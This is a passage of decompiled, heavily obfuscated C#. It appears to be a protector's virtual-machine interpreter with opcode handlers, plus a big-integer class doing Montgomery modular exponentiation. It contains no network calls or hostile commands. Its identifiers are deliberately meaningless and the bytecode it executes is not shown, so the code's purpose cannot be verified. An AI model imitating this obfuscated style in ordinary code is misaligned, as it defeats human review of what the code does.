		int num = ((global::_000F)_000E)._0008();
		FieldInfo fieldInfo = _0008._0008(num);
		_0008._0003(new _0006_2000(fieldInfo, null));
	}

	private global::_0008_2004 _0008(_0003_2001_2000 _0008)
	{
		switch (_0008._0008())
		{
		case 2:
		{
			_0008_2002 obj7 = new _0008_2002();
			obj7._0008(_0008._0008());
			obj7._000E(_0008._0008());
			obj7._0008(_0008._0008());
			obj7._000E(_0008._0002());
			obj7._0008(_0008._0002());
			_0008_2002 obj8 = obj7;
			int num5 = _0008._0003();
			global::_0003[] array3 = new global::_0003[num5];
			for (int k = 0; k < num5; k++)
			{
				int num6 = k;
				global::_0003 obj9 = new global::_0003();
				obj9._0008((byte)1);
				obj9._0008(_0008._0002());
				array3[num6] = obj9;
			}
			obj8._0008(array3);
			return obj8;
		}
		case 1:
		{
			_000E_2004 obj11 = new _000E_2004();
			global::_0003 obj12 = new global::_0003();
			obj12._0008((byte)1);
			obj12._0008(_0008._0002());
			obj11._0008(obj12);
			obj11._0008(_0008._0008());
			obj11._0008(_0008._0008());
			return obj11;
		}
		case 3:
		{
			_0003_2009 obj10 = new _0003_2009();
			obj10._0008(_0008._0002());
			obj10._000E(_0008._0002());
			return obj10;
		}
		case 0:
		{
			_0008_200B obj2 = new _0008_200B();
			global::_0003 obj3 = new global::_0003();
			obj3._0008((byte)1);
			obj3._0008(_0008._0002());
			obj2._0008(obj3);
			obj2._0008(_0008._0008());
			obj2._0008(_0008._0008());
			global::_0003 obj4 = new global::_0003();
			obj4._0008((byte)1);
			obj4._0008(_0008._0002());
			obj2._000E(obj4);
			int num = _0008._0003();
			global::_0003[] array = new global::_0003[num];
			for (int i = 0; i < num; i++)
			{
				int num2 = i;
				global::_0003 obj5 = new global::_0003();
				obj5._0008((byte)1);
				obj5._0008(_0008._0002());
				array[num2] = obj5;
			}
			obj2._0008(array);
			int num3 = _0008._0003();
			global::_0003[] array2 = new global::_0003[num3];
			for (int j = 0; j < num3; j++)
			{
				int num4 = j;
				global::_0003 obj6 = new global::_0003();
				obj6._0008((byte)1);
				obj6._0008(_0008._0002());
				array2[num4] = obj6;
			}
			obj2._000E(array2);
			return obj2;
		}
		case 4:
		{
			_0005_2002 obj = new _0005_2002();
			obj._0008(_0008._0008());
			return obj;
		}
		default:
			throw new ArgumentOutOfRangeException();
		}
	}

	private static void _000F_2008_2000(_0005_200A _0008, global::_0005 _000E)
	{
		object obj = _0008._000E()._0005_2008_2006_2000_0008();
		long num = _0008._0008();
		Array array = (Array)_0008._000E()._0005_2008_2006_2000_0008();
		Type elementType = array.GetType().GetElementType();
		if (elementType == typeof(sbyte))
		{
			global::_0005 obj2 = global::_0005._0008(obj, typeof(sbyte));
			((sbyte[])array)[num] = (sbyte)obj2._0005_2008_2006_2000_0008();
		}
		else if (elementType == typeof(byte))
		{
			global::_0005 obj3 = global::_0005._0008(obj, typeof(byte));
			((byte[])array)[num] = (byte)obj3._0005_2008_2006_2000_0008();
		}
		else if (elementType == typeof(bool))
		{
			global::_0005 obj4 = global::_0005._0008(obj, typeof(bool));
			((bool[])array)[num] = (bool)obj4._0005_2008_2006_2000_0008();
		}
		else if (elementType.IsEnum)
		{
			_0008._0008(elementType, obj, num, array);
		}
		else
		{
			_0008._0008(typeof(sbyte), obj, num, array);
		}
	}

	private static void _0006_2004_2007(_0005_200A _0008, global::_0005 _000E)
	{
	}

	private void _000E_2001(bool _0008)
	{
		global::_0005 obj = _000E();
		_0003(new global::_000F(obj._0008() switch
		{
			1 => (!_0008) ? ((ushort)((global::_000F)obj)._0008()) : checked((ushort)(uint)((global::_000F)obj)._0008()), 
			13 => (!_0008) ? ((ushort)((_000E_2009)obj)._0008()) : checked((ushort)(ulong)((_000E_2009)obj)._0008()), 
			19 => (!_0008) ? ((ushort)Convert.ToUInt64(((_0008_0003)obj)._0008())) : checked((ushort)Convert.ToUInt64(((_0008_0003)obj)._0008())), 
			8 => (!_0008) ? ((ushort)((_0005_2009)obj)._0008()) : checked((ushort)((_0005_2009)obj)._0008()), 
			0 => (IntPtr.Size != 4) ? ((!_0008) ? ((ushort)(long)((_0005_2003)obj)._0008()) : checked((ushort)(ulong)(long)((_0005_2003)obj)._0008())) : ((!_0008) ? ((ushort)(int)((_0005_2003)obj)._0008()) : checked((ushort)(int)((_0005_2003)obj)._0008())), 
			20 => (UIntPtr.Size != 4) ? ((!_0008) ? ((ushort)(ulong)((_0003_2006)obj)._0008()) : checked((ushort)(ulong)((_0003_2006)obj)._0008())) : ((!_0008) ? ((ushort)(uint)((_0003_2006)obj)._0008()) : checked((ushort)(uint)((_0003_2006)obj)._0008())), 
			_ => throw new InvalidOperationException(), 
		}));
	}

	private static void _0005_2009(_0005_200A _0008, global::_0005 _000E)
	{
		global::_0005 obj = _0008._000E();
		if (global::_0005_200A._0008(_0008._000E(), obj))
		{
			uint num = ((_000F_2008)_000E)._0008();
			_0008._0008(num);
		}
	}

	private static void _0006_200B(_0005_200A _0008, global::_0005 _000E)
	{
		Array array = (Array)_0008._000E()._0005_2008_2006_2000_0008();
		_0008._0003(new global::_000F(array.Length));
	}

	private static void _0006_200A_2007(_0005_200A _0008, global::_0005 _000E)
	{
		_0008._0002_2001(_0008: true);
	}

	private void _000E()
	{
		if (!this.m__000F_2006._0008())
		{
			lock (this.m__000F_2006)
			{
				if (!this.m__000F_2006._0008())
				{
					global::_0005_200A.m__000F_2001 = _0008(this.m__000F_2006);
					_000E_2001();
					this.m__000F_2006._0008(_0008: true);
				}
			}
		}
		if (global::_0005_200A.m__000F_2001 == null)
		{
			global::_0005_200A.m__000F_2001 = _0008(this.m__000F_2006);
		}
	}

	private static void _0006_2001_2000(_0005_200A _0008, global::_0005 _000E)
	{
		_0008._0008(typeof(float));
	}

	private static void _0005_2008_2000(_0005_200A _0008, global::_0005 _000E)
	{
		int num = ((global::_000F)_000E)._0008();
		Type type = _0008._0008(num, _000E: true);
		global::_0005 obj = global::_0005._0008(_0008._000E()._0005_2008_2006_2000_0008(), type);
		obj._0008(type);
		_0008._0003(obj);
	}

	private static _000E_2005 _0008(_0003_2001_2000 _0008)
	{
		_000E_2005 obj = new _000E_2005();
		obj._000E(_0008._0008());
		obj._0008(_0008._0002());
		obj._0008(_0008._0008());
		obj._000E(_0008._0008());
		obj._0006(_0008._0008());
		obj._0003(_0008._0008());
		return obj;
	}

	private static void _0003_2009(_0005_200A _0008, global::_0005 _000E)
	{
		int num = ((global::_000F)_000E)._0008();
		global::_0003 obj = _0008._0008(num);
		object obj2 = ((obj._0008() == 0) ? _0008._0008(obj._0008()) : (obj._0008()._0008_2004_2008_2006_2000_0008() switch
		{
			2 => _0008._0008(num, _000E: true).TypeHandle, 
			0 => _0008._0008(num).MethodHandle, 
			1 => _0008._0008(num).FieldHandle, 
			_ => throw new InvalidOperationException(), 
		}));
		_0008_200A obj3 = new _0008_200A();
		obj3._0008(obj2);
		_0008._0003(obj3);
	}

	private static void _000E_2004_2007(_0005_200A _0008, global::_0005 _000E)
	{
		global::_0005 obj = _0008._000E();
		global::_0005 obj2 = _0008._000E();
		if ((obj2._0008() != 8) ? (!_0003(obj2, obj)) : (!_0006(obj2, obj)))
		{
			uint num = ((_000F_2008)_000E)._0008();
			_0008._0008(num);
		}
	}

	private static void _0005_2002_2000(_0005_200A _0008, global::_0005 _000E)
	{
	}

	private global::_0005 _0008(global::_0005 _0008, global::_0005 _000E)
	{
		if (_0008._0008() == 1)
		{
			if (_000E._0008() == 1)
			{
				int num = ((global::_000F)_0008)._0008();
				int num2 = ((global::_000F)_000E)._0008();
				return new global::_000F(num << num2);
			}
			if (_000E._0008() == 19)
			{
				return this._0008(_0008, (global::_0005)new global::_000F(Convert.ToInt32(_000E._0005_2008_2006_2000_0008())));
			}
		}
		if (_0008._0008() == 13)
		{
			if (_000E._0008() == 1)
			{
				long num3 = ((_000E_2009)_0008)._0008();
				int num4 = ((global::_000F)_000E)._0008();
				return new _000E_2009(num3 << num4);
			}
			if (_000E._0008() == 19)
			{
				return this._0008(_0008, (global::_0005)new global::_000F(Convert.ToInt32(_000E._0005_2008_2006_2000_0008())));
			}
		}
		if (_0008._0008() == 19)
		{
			Type underlyingType = Enum.GetUnderlyingType(_0008._0005_2008_2006_2000_0008().GetType());
			if (underlyingType == typeof(long) || underlyingType == typeof(ulong))
			{
				return this._0008((global::_0005)new _000E_2009(Convert.ToInt64(_0008._0005_2008_2006_2000_0008())), _000E);
			}
			return this._0008((global::_0005)new global::_000F(Convert.ToInt32(_0008._0005_2008_2006_2000_0008())), _000E);
		}
		throw new InvalidOperationException();
	}

	private int _0008()
	{
		return 1729138507;
	}

	private static void _0008_2006(_0005_200A _0008, global::_0005 _000E)
	{
		_0008._0005_2001(_0008: false);
	}

	private static global::_0005 _0006(global::_0005 _0008, global::_0005 _000E, bool _0006, bool _0003)
	{
		if (!_0003)
		{
			long num = ((_000E_2009)_0008)._0008();
			long num2 = ((_000E_2009)_000E)._0008();
			long num3 = ((!_0006) ? (num - num2) : checked(num - num2));
			return new _000E_2009(num3);
		}
		ulong num4 = (ulong)((_000E_2009)_0008)._0008();
		ulong num5 = (ulong)((_000E_2009)_000E)._0008();
		ulong num6 = ((!_0006) ? (num4 - num5) : checked(num4 - num5));
		return new _000E_2009((long)num6);
	}

	private static void _000F_2003(_0005_200A _0008, global::_0005 _000E)
	{
		_0008._0003_2001(_0008: true);
	}

	private void _0008(_0003_2001 _0008)
	{
		this.m__000E_2001 = _0008._000E;
		this.m__0008_2006 = _0008._0003;
	}

	private bool _0008(MethodBase _0008, object _000E, global::_0005[] _0006, object[] _0003, bool _0002, ref object _0005)
	{
		Type declaringType = _0008.DeclaringType;
		if (declaringType == null)
		{
			return false;
		}
		if (declaringType == global::_0005_200A.m__0002_2006 && _0008.Name == _0006_001A._0008(588429162) && _0003.Length == 2 && _0008.ToString() == _0006_001A._0008(588429060))
		{
			global::_0006_2009._0008((Array)_0003[0], (RuntimeFieldHandle)_0003[1]);
			return true;
		}
		return false;
	}

	private static void _000E_200A_2007(_0005_200A _0008, global::_0005 _000E)
	{
		_0008._0003(_000E);
	}

	private static void _0002_200B_2000(_0005_200A _0008, global::_0005 _000E)
	{
		throw new NotSupportedException(_0006_001A._0008(588428985));
	}

	private static void _0002_2006_2000(_0005_200A _0008, global::_0005 _000E)
	{
		int num = ((global::_000F)_000E)._0008();
		FieldInfo fieldInfo = _0008._0008(num);
		global::_0005 obj = _0008._000E();
		if (obj is global::_0003_2001 obj2)
		{
			obj = _0008._0008(obj2);
		}
		object obj3 = obj._0005_2008_2006_2000_0008();
		if (obj3 == null)
		{
			throw new NullReferenceException();
		}
		_0008._0003(global::_0005._0008(fieldInfo.GetValue(obj3), fieldInfo.FieldType));
	}

	public static void _0008<T>(T[] _0008, Comparison<T> _000E)
	{
		KeyValuePair<int, T>[] array = new KeyValuePair<int, T>[_0008.Length];
		for (int i = 0; i < _0008.Length; i++)
		{
			array[i] = new KeyValuePair<int, T>(i, _0008[i]);
		}
		Array.Sort(array, _0008, new _0002_2001<T>(_000E));
	}

	private static void _000F_2009(_0005_200A _0008, global::_0005 _000E)
	{
		int num = ((global::_000F)_000E)._0008();
		Type t = _0008._0008(num, _000E: true);
		_0008._0003(new global::_000F(Marshal.SizeOf(t)));
	}

	private static void _0005_2005(_0005_200A _0008, global::_0005 _000E)
	{
		_0008._000E(_0008: false);
	}

	private static void _000E_200B_2000(_0005_200A _0008, global::_0005 _000E)
	{
		_0008._0006(typeof(float));
	}

	private static void _0008_200A_2007(_0005_200A _0008, global::_0005 _000E)
	{
		_0008._0006_2001(_0008: false);
	}
}
internal sealed class _0005_200B
{
	private static readonly int[] m__0008;

	public static readonly _0005_200B _000E;

	public static readonly _0005_200B _0006;

	private static readonly byte[] m__0003;

	private int[] _0002;

	private int _0005;

	private int _000F = -1;

	private int _0008_2001;

	static _0005_200B()
	{
		_0005_200B.m__0008 = new int[0];
		_0005_200B.m__0003 = new byte[256]
		{
			0, 1, 2, 2, 3, 3, 3, 3, 4, 4,
			4, 4, 4, 4, 4, 4, 5, 5, 5, 5,
			5, 5, 5, 5, 5, 5, 5, 5, 5, 5,
			5, 5, 6, 6, 6, 6, 6, 6, 6, 6,
			6, 6, 6, 6, 6, 6, 6, 6, 6, 6,
			6, 6, 6, 6, 6, 6, 6, 6, 6, 6,
			6, 6, 6, 6, 7, 7, 7, 7, 7, 7,
			7, 7, 7, 7, 7, 7, 7, 7, 7, 7,
			7, 7, 7, 7, 7, 7, 7, 7, 7, 7,
			7, 7, 7, 7, 7, 7, 7, 7, 7, 7,
			7, 7, 7, 7, 7, 7, 7, 7, 7, 7,
			7, 7, 7, 7, 7, 7, 7, 7, 7, 7,
			7, 7, 7, 7, 7, 7, 7, 7, 8, 8,
			8, 8, 8, 8, 8, 8, 8, 8, 8, 8,
			8, 8, 8, 8, 8, 8, 8, 8, 8, 8,
			8, 8, 8, 8, 8, 8, 8, 8, 8, 8,
			8, 8, 8, 8, 8, 8, 8, 8, 8, 8,
			8, 8, 8, 8, 8, 8, 8, 8, 8, 8,
			8, 8, 8, 8, 8, 8, 8, 8, 8, 8,
			8, 8, 8, 8, 8, 8, 8, 8, 8, 8,
			8, 8, 8, 8, 8, 8, 8, 8, 8, 8,
			8, 8, 8, 8, 8, 8, 8, 8, 8, 8,
			8, 8, 8, 8, 8, 8, 8, 8, 8, 8,
			8, 8, 8, 8, 8, 8, 8, 8, 8, 8,
			8, 8, 8, 8, 8, 8, 8, 8, 8, 8,
			8, 8, 8, 8, 8, 8
		};
		_0005_200B._000E = new _0005_200B(0, _0005_200B.m__0008, _0006: false);
		_0005_200B._000E._000F = 0;
		_0005_200B._0006 = _0008(1uL);
	}

	public _0005_200B(int _0008, int[] _000E, bool _0006)
	{
		if (_0006)
		{
			int i;
			for (i = 0; i < _000E.Length && _000E[i] == 0; i++)
			{
			}
			if (i == _000E.Length)
			{
				_0005 = 0;
				_0002 = _0005_200B.m__0008;
				return;
			}
			_0005 = _0008;
			if (i == 0)
			{
				_0002 = _000E;
				return;
			}
			_0002 = new int[_000E.Length - i];
			Array.Copy(_000E, i, _0002, 0, _0002.Length);
		}
		else
		{
			_0005 = _0008;
			_0002 = _000E;
		}
	}

	public _0005_200B(int _0008, byte[] _000E)
		: this(_0008, _000E, 0, _000E.Length)
	{
	}

	public _0005_200B(int _0008, byte[] _000E, int _0006, int _0003)
	{
		if (_0008 == 0)
		{
			_0005 = 0;
			_0002 = _0005_200B.m__0008;
		}
		else
		{
			_0002 = _0005_200B._0008(_000E, _0006, _0003);
			_0005 = ((_0002.Length >= 1) ? _0008 : 0);
		}
	}

	public int[] _0008()
	{
		return _0002;
	}

	private static int _0008(int _0008)
	{
		return (_0008 + 8 - 1) / 8;
	}

	private static int[] _0008(byte[] _0008, int _000E, int _0006)
	{
		int num = _000E + _0006;
		int i;
		for (i = _000E; i < num && _0008[i] == 0; i++)
		{
		}
		if (i >= num)
		{
			return _0005_200B.m__0008;
		}
		int num2 = (num - i + 3) / 4;
		int num3 = (num - i) % 4;
		if (num3 == 0)
		{
			num3 = 4;
		}
		if (num2 < 1)
		{
			return _0005_200B.m__0008;
		}
		int[] array = new int[num2];
		int num4 = 0;
		int num5 = 0;
		for (int j = i; j < num; j++)
		{
			num4 <<= 8;
			num4 |= _0008[j] & 0xFF;
			num3--;
			if (num3 <= 0)
			{
				array[num5] = num4;
				num5++;
				num3 = 4;
				num4 = 0;
			}
		}
		if (num5 < array.Length)
		{
			array[num5] = num4;
		}
		return array;
	}

	private static int _0008(int _0008, int _000E, int[] _0006)
	{
		while (true)
		{
			if (_000E >= _0006.Length)
			{
				return 0;
			}
			if (_0006[_000E] != 0)
			{
				break;
			}
			_000E++;
		}
		int num = 32 * (_0006.Length - _000E - 1);
		int num2 = _0006[_000E];
		return num + _0005_200B._000E(num2);
	}

	public int _0008()
	{
		if (_000F == -1)
		{
			_000F = ((_0005 != 0) ? _0008(_0005, 0, _0002) : 0);
		}
		return _000F;
	}

	private static int _000E(int _0008)
	{
		uint num = (uint)_0008 >> 24;
		if (num != 0)
		{
			return 24 + _0005_200B.m__0003[num];
		}
		num = (uint)_0008 >> 16;
		if (num != 0)
		{
			return 16 + _0005_200B.m__0003[num];
		}
		num = (uint)_0008 >> 8;
		if (num != 0)
		{
			return 8 + _0005_200B.m__0003[num];
		}
		return _0005_200B.m__0003[_0008];
	}

	public int _0008(object _0008)
	{
		return this._0008((_0005_200B)_0008);
	}

	private static int _0008(int _0008, int[] _000E, int _0006, int[] _0003)
	{
		while (_0008 != _000E.Length && _000E[_0008] == 0)
		{
			_0008++;
		}
		while (_0006 != _0003.Length && _0003[_0006] == 0)
		{
			_0006++;
		}
		return _0005_200B._000E(_0008, _000E, _0006, _0003);
	}

	private static int _000E(int _0008, int[] _000E, int _0006, int[] _0003)
	{
		int num = _000E.Length - _0003.Length - (_0008 - _0006);
		if (num != 0)
		{
			if (num >= 0)
			{
				return 1;
			}
			return -1;
		}
		while (_0008 < _000E.Length)
		{
			uint num2 = (uint)_000E[_0008++];
			uint num3 = (uint)_0003[_0006++];
			if (num2 != num3)
			{
				if (num2 >= num3)
				{
					return 1;
				}
				return -1;
			}
		}
		return 0;
	}

	public int _0008(_0005_200B _0008)
	{
		if (_0005 >= _0008._0005)
		{
			if (_0005 <= _0008._0005)
			{
				if (_0005 != 0)
				{
					return _0005 * _000E(0, _0002, 0, _0008._0002);
				}
				return 0;
			}
			return 1;
		}
		return -1;
	}

	public override bool Equals(object _0008)
	{
		if (_0008 == this)
		{
			return true;
		}
		if (!(_0008 is _0005_200B obj))
		{
			return false;
		}
		if (_0005 == obj._0005)
		{
			return this._0008(obj);
		}
		return false;
	}

	public override int GetHashCode()
	{
		int num = _0002.Length;
		if (_0002.Length != 0)
		{
			num ^= _0002[0];
			if (_0002.Length > 1)
			{
				num ^= _0002[_0002.Length - 1];
			}
		}
		return num;
	}

	private bool _0008(_0005_200B _0008)
	{
		_ = _0008._0002;
		if (_0002.Length != _0008._0002.Length)
		{
			return false;
		}
		for (int i = 0; i < _0002.Length; i++)
		{
			if (_0002[i] != _0008._0002[i])
			{
				return false;
			}
		}
		return true;
	}

	public _0005_200B _0008(_0005_200B _0008, _0005_200B _000E)
	{
		if (_000E.Equals(_0005_200B._0006))
		{
			return _0005_200B._000E;
		}
		if (_0008._0005 == 0)
		{
			return _0005_200B._0006;
		}
		if (_0005 == 0)
		{
			return _0005_200B._000E;
		}
		_0005_200B obj = this;
		if (!_0008.Equals(_0005_200B._0006))
		{
			obj = _0005_200B._0008(obj, _0008._0002[0], _000E);
		}
		return obj;
	}

	private static _0005_200B _0008(_0005_200B _0008, int _000E, _0005_200B _0006)
	{
		int num = _0006._0002.Length;
		int num2 = 32 * num;
		bool flag = _0006._0008() + 2 <= num2;
		uint num3 = (uint)_0006._000E();
		_0008 = _0008._0008(num2)._0008(_0006);
		int[] array = new int[num + 1];
		int[] array2 = _0008._0002;
		if (array2.Length < num)
		{
			int[] array3 = new int[num];
			Buffer.BlockCopy(array2, 0, array3, num - array2.Length, array2.Length * 4);
			array2 = array3;
		}
		int[] array4 = _0005_200B._0008(array2);
		_0005_200B._0008(array, array4, _0006._0002, num3, flag);
		int[] array5 = _0005_200B._0008(_000E);
		int num4 = array5[0];
		int num5 = num4 >> 8;
		num5--;
		int num6 = 1;
		while ((num4 = array5[num6++]) != -1)
		{
			int num7 = num5 + 1;
			for (int i = 0; i < num7; i++)
			{
				_0005_200B._0008(array, array4, _0006._0002, num3, flag);
			}
			_0005_200B._0008(array, array4, array2, _0006._0002, num3, flag);
			num5 = num4 >> 8;
		}
		for (int j = 0; j < num5; j++)
		{
			_0005_200B._0008(array, array4, _0006._0002, num3, flag);
		}
		_0005_200B._0008(array4, _0006._0002, num3);
		return new _0005_200B(1, array4, _0006: true);
	}

	private static int _0006(int _0008)
	{
		int num = _0008 + (((_0008 + 1) & 4) << 1);
		num *= 2 - _0008 * num;
		num *= 2 - _0008 * num;
		return num * (2 - _0008 * num);
	}

	private int _000E()
	{
		if (_0008_2001 != 0)
		{
			return _0008_2001;
		}
		int num = -_0002[_0002.Length - 1];
		return _0008_2001 = _0006(num);
	}

	private static void _0008(int[] _0008, int[] _000E, uint _0006)
	{
		int num = _000E.Length;
		for (int num2 = num - 1; num2 >= 0; num2--)
		{
			uint num3 = (uint)_0008[num - 1];
			ulong num4 = num3 * _0006;
			ulong num5 = num4 * (uint)_000E[num - 1] + num3;
			num5 >>= 32;
			for (int num6 = num - 2; num6 >= 0; num6--)
			{
				num5 += num4 * (uint)_000E[num6] + (uint)_0008[num6];
				_0008[num6 + 1] = (int)num5;
				num5 >>= 32;
			}
			_0008[0] = (int)num5;
		}
		if (_0005_200B._0008(0, _0008, 0, _000E) >= 0)
		{
			_0005_200B._0008(0, _0008, 0, _000E);
		}
	}

	private static void _0008(int[] _0008, int[] _000E, int[] _0006, int[] _0003, uint _0002, bool _0005)
	{
		int num = _0003.Length;
		if (num == 1)
		{
			_000E[0] = (int)_0005_200B._0008((uint)_000E[0], (uint)_0006[0], (uint)_0003[0], _0002);
			return;
		}
		uint num2 = (uint)_0006[num - 1];
		ulong num3 = (uint)_000E[num - 1];
		ulong num4 = num3 * num2;
		ulong num5 = (uint)(int)num4 * _0002;
		ulong num6 = num5 * (uint)_0003[num - 1];
		num4 += (uint)num6;
		num4 = (num4 >> 32) + (num6 >> 32);
		for (int num7 = num - 2; num7 >= 0; num7--)
		{
			ulong num8 = num3 * (uint)_0006[num7];
			num6 = num5 * (uint)_0003[num7];
			num4 += (num8 & 0xFFFFFFFFu) + (uint)num6;
			_0008[num7 + 2] = (int)num4;
			num4 = (num4 >> 32) + (num8 >> 32) + (num6 >> 32);
		}
		_0008[1] = (int)num4;
		int num9 = (int)(num4 >> 32);
		for (int num10 = num - 2; num10 >= 0; num10--)
		{
			uint num11 = (uint)_0008[num];
			ulong num12 = (uint)_000E[num10];
			ulong num13 = num12 * num2;
			ulong num14 = (num13 & 0xFFFFFFFFu) + num11;
			ulong num15 = (uint)(int)num14 * _0002;
			ulong num16 = num15 * (uint)_0003[num - 1];
			num14 += (uint)num16;
			num14 = (num14 >> 32) + (num13 >> 32) + (num16 >> 32);
			for (int num17 = num - 2; num17 >= 0; num17--)
			{
				num13 = num12 * (uint)_0006[num17];
				num16 = num15 * (uint)_0003[num17];
				num14 += (num13 & 0xFFFFFFFFu) + (uint)num16 + (uint)_0008[num17 + 1];
				_0008[num17 + 2] = (int)num14;
				num14 = (num14 >> 32) + (num13 >> 32) + (num16 >> 32);
			}
			num14 += (uint)num9;
			_0008[1] = (int)num14;
			num9 = (int)(num14 >> 32);
		}
		_0008[0] = num9;
		if (!_0005 && _0005_200B._0008(0, _0008, 0, _0003) >= 0)
		{
			_0005_200B._0008(0, _0008, 0, _0003);
		}
		Array.Copy(_0008, 1, _000E, 0, num);
	}

	private static void _0008(int[] _0008, int[] _000E, int[] _0006, uint _0003, bool _0002)
	{
		int num = _0006.Length;
		if (num == 1)
		{
			uint num2 = (uint)_000E[0];
			_000E[0] = (int)_0005_200B._0008(num2, num2, (uint)_0006[0], _0003);
			return;
		}
		ulong num3 = (uint)_000E[num - 1];
		ulong num4 = num3 * num3;
		ulong num5 = (uint)(int)num4 * _0003;
		ulong num6 = num5 * (uint)_0006[num - 1];
		num4 += (uint)num6;
		num4 = (num4 >> 32) + (num6 >> 32);
		for (int num7 = num - 2; num7 >= 0; num7--)
		{
			ulong num8 = num3 * (uint)_000E[num7];
			num6 = num5 * (uint)_0006[num7];
			num4 += (num6 & 0xFFFFFFFFu) + (uint)((int)num8 << 1);
			_0008[num7 + 2] = (int)num4;
			num4 = (num4 >> 32) + (num8 >> 31) + (num6 >> 32);
		}
		_0008[1] = (int)num4;
		int num9 = (int)(num4 >> 32);
		for (int num10 = num - 2; num10 >= 0; num10--)
		{
			uint num11 = (uint)_0008[num];
			ulong num12 = num11 * _0003;
			ulong num13 = num12 * (uint)_0006[num - 1] + num11;
			num13 >>= 32;
			for (int num14 = num - 2; num14 > num10; num14--)
			{
				num13 += num12 * (uint)_0006[num14] + (uint)_0008[num14 + 1];
				_0008[num14 + 2] = (int)num13;
				num13 >>= 32;
			}
			ulong num15 = (uint)_000E[num10];
			ulong num16 = num15 * num15;
			ulong num17 = num12 * (uint)_0006[num10];
			num13 += (num16 & 0xFFFFFFFFu) + (uint)num17 + (uint)_0008[num10 + 1];
			_0008[num10 + 2] = (int)num13;
			num13 = (num13 >> 32) + (num16 >> 32) + (num17 >> 32);
			for (int num18 = num10 - 1; num18 >= 0; num18--)
			{
				ulong num19 = num15 * (uint)_000E[num18];
				ulong num20 = num12 * (uint)_0006[num18];
				num13 += (num20 & 0xFFFFFFFFu) + (uint)((int)num19 << 1) + (uint)_0008[num18 + 1];
				_0008[num18 + 2] = (int)num13;
				num13 = (num13 >> 32) + (num19 >> 31) + (num20 >> 32);
			}
			num13 += (uint)num9;
			_0008[1] = (int)num13;
			num9 = (int)(num13 >> 32);
		}
		_0008[0] = num9;
		if (!_0002 && _0005_200B._0008(0, _0008, 0, _0006) >= 0)
		{
			_0005_200B._0008(0, _0008, 0, _0006);
		}
		Array.Copy(_0008, 1, _000E, 0, num);
	}

	private static uint _0008(uint _0008, uint _000E, uint _0006, uint _0003)
	{
		ulong num = (ulong)_0008 * (ulong)_000E;
		uint num2 = (uint)(int)num * _0003;
		ulong num3 = _0006;
		ulong num4 = num3 * num2;
		num += (uint)num4;
		num = (num >> 32) + (num4 >> 32);
		if (num > num3)
		{
			num -= num3;
		}
		return (uint)num;
	}

	private static int[] _0008(int _0008)
	{
		int num = _000E(_0008);
		int[] array = new int[num + 2];
		int num2 = 0;
		int i = 33 - num;
		_0008 <<= i;
		int num3 = 0;
		for (; i < 32; i++)
		{
			if (_0008 < 0)
			{
				array[num2++] = 1 | (num3 << 8);
				num3 = 0;
			}
			else
			{
				num3++;
			}
			_0008 <<= 1;
		}
		array[num2++] = 1 | (num3 << 8);
		array[num2] = -1;
		return array;
	}

	private static int[] _0008(int[] _0008, int _000E)
	{
		int num = _000E >>> 5;
		int num2 = _000E & 0x1F;
		int num3 = _0008.Length;
		int[] array;
		if (num2 == 0)
		{
			array = new int[num3 + num];
			_0008.CopyTo(array, 0);
		}
		else
		{
			int num4 = 0;
			int num5 = 32 - num2;
			int num6 = _0008[0] >>> num5;
			if (num6 != 0)
			{
				array = new int[num3 + num + 1];
				array[num4++] = num6;
			}
			else
			{
				array = new int[num3 + num];
			}
			int num7 = _0008[0];
			for (int i = 0; i < num3 - 1; i++)
			{
				int num8 = _0008[i + 1];
				array[num4++] = (num7 << num2) | (num8 >>> num5);
				num7 = num8;
			}
			array[num4] = _0008[num3 - 1] << num2;
		}
		return array;
	}

	private _0005_200B _0008(int _0008)
	{
		if (_0005 == 0 || _0002.Length == 0)
		{
			return _0005_200B._000E;
		}
		if (_0008 == 0)
		{
			return this;
		}
		_0005_200B obj = new _0005_200B(_0005, _0005_200B._0008(_0002, _0008), _0006: true);
		if (_000F != -1)
		{
			obj._000F = _000F + _0008;
		}
		return obj;
	}

	private static void _0008(int _0008, int[] _000E, int _0006)
	{
		int num = (_0006 >>> 5) + _0008;
		int num2 = _0006 & 0x1F;
		int num3 = _000E.Length - 1;
		if (num != _0008)
		{
			int num4 = num - _0008;
			for (int num5 = num3; num5 >= num; num5--)
			{
				_000E[num5] = _000E[num5 - num4];
			}
			for (int num6 = num - 1; num6 >= _0008; num6--)
			{
				_000E[num6] = 0;
			}
		}
		if (num2 != 0)
		{
			int num7 = 32 - num2;
			int num8 = _000E[num3];
			for (int num9 = num3; num9 > num; num9--)
			{
				int num10 = _000E[num9 - 1];
				_000E[num9] = (num8 >>> num2) | (num10 << num7);
				num8 = num10;
			}
			_000E[num] >>>= num2;
		}
	}

	private static void _0008(int _0008, int[] _000E)
	{
		int num = _000E.Length;
		int num2 = _000E[num - 1];
		while (--num > _0008)
		{
			int num3 = _000E[num - 1];
			_000E[num] = (num2 >>> 1) | (num3 << 31);
			num2 = num3;
		}
		_000E[_0008] >>>= 1;
	}

	public int _0006()
	{
		return _0005;
	}

	private static int[] _0008(int _0008, int[] _000E, int _0006, int[] _0003)
	{
		int num = _000E.Length;
		int num2 = _0003.Length;
		int num3 = 0;
		do
		{
			long num4 = (_000E[--num] & 0xFFFFFFFFu) - (_0003[--num2] & 0xFFFFFFFFu) + num3;
			_000E[num] = (int)num4;
			num3 = (int)(num4 >> 63);
		}
		while (num2 > _0006);
		if (num3 != 0)
		{
			while (--_000E[--num] == -1)
			{
			}
		}
		return _000E;
	}

	public byte[] _0008()
	{
		if (_0005 == 0)
		{
			return new byte[0];
		}
		byte[] array = new byte[_0008(this._0008())];
		_0008(array, 0);
		return array;
	}

	public int _0003()
	{
		return _0008((byte[])null, 0);
	}

	public int _0008(byte[] _0008, int _000E)
	{
		if (_0005 == 0)
		{
			return 0;
		}
		int num = _0005_200B._0008(this._0008());
		if (_0008 == null)
		{
			return num;
		}
		int num2 = _0002.Length;
		int num3 = _000E + num;
		if (num3 > _0008.Length)
		{
			throw new IndexOutOfRangeException();
		}
		while (num2 > 1)
		{
			uint num4 = (uint)_0002[--num2];
			_0008[--num3] = (byte)num4;
			_0008[--num3] = (byte)(num4 >> 8);
			_0008[--num3] = (byte)(num4 >> 16);
			_0008[--num3] = (byte)(num4 >> 24);
		}
		uint num5;
		for (num5 = (uint)_0002[0]; num5 > 255; num5 >>= 8)
		{
			_0008[--num3] = (byte)num5;
		}
		_0008[--num3] = (byte)num5;
		return num;
	}

	private static _0005_200B _0008(ulong _0008)
	{
		int num = (int)(_0008 >> 32);
		int num2 = (int)_0008;
		if (num != 0)
		{
